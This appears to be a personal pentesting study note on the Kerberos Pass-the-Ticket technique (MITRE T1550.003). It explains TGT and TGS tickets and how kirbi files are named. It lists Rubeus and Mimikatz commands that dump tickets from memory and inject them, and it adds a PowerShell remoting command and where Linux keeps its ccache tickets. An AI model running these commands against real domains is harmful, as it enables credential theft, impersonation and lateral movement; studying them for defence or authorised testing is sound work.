T1550.003

Instead of using NTLM hashes, Kerberos ticket TGT is used to request TGS, which can then be used to access a particular resource. TGS have access to one resource, TGT can be use to request TGS that user is allowed to connect to. 

Other techniques that abuses **Pass-The-Ticket** mechanism
![[Pasted image 20261216183434.png]]

| Techniques         | Note                                       |
| ------------------ | ------------------------------------------ |
| Over Pass the Hash | Using NTLM -> Ticket [[OverPass the hash]] |
| Golden ticket      | [[Golden Ticket]]                          |

# Windows
Kirbi filename: `[randomvalue]-username@service-domain.local.kirbi`
Tickets that ends with `$` (WS01$@krbtgt-DOMAIN.kirbi) is that own computer, computer account that is use to authenticate to the AD (unless other conditions, Unconstraint Delegation)

| Tickets    | Format                          | Impact?                                                                                                                             |
| ---------- | ------------------------------- | ----------------------------------------------------------------------------------------------------------------------------------- |
| TGT ticket | @krbtgt-<br>                    | Acts as that user. You can request a TGS for **any** service the user has access to. Valid about 10 hours (renewable up to 7 days). |
| TGS ticket | @cifs-<br>@host-<br>@ldap-dc01- | Only works for **that service on that host** (that SPN)                                                                             |
(Rubeus) Harvesting tickets (`.kirbi` files)
```
Rubeus.exe dump /nowrap
```
(Mimikatz) Harvesting tickets (`.kirbi` files)
```
sekurlsa::tickets /export
```
## Importing Tickets
(Rubeus) Importing from `.kirbi` file
```
Rubeus.exe ptt /ticket:<.kirbi_FILE>
```
(Rubeus) Importing from BASE64 `.kirbi` file
```
Rubeus.exe ptt /ticket:<BASE64_.kirbi_FILE>
```
(Mimikatz) Importing `.kirbi` file
```
kerberos:ptt "<.kirbi_FILE>"
```
## Powershell Remoting
Uses HTTP 5985 and HTTPs 5986 to connect to a remote powershell session. 
One of the below requirements:
- Administrative permissions
- Remote Management User group
- Explicit Powershell Remoting permissions

```powershell
Enter-PSSession -ComputerName <COMPUTER_NAME>
```

# Linux
Linux machines store Kerberos tickets as `ccache` files in `/tmp`. By default location of Kerberos ticket is stored in `KRB5CCNAME` environment variable 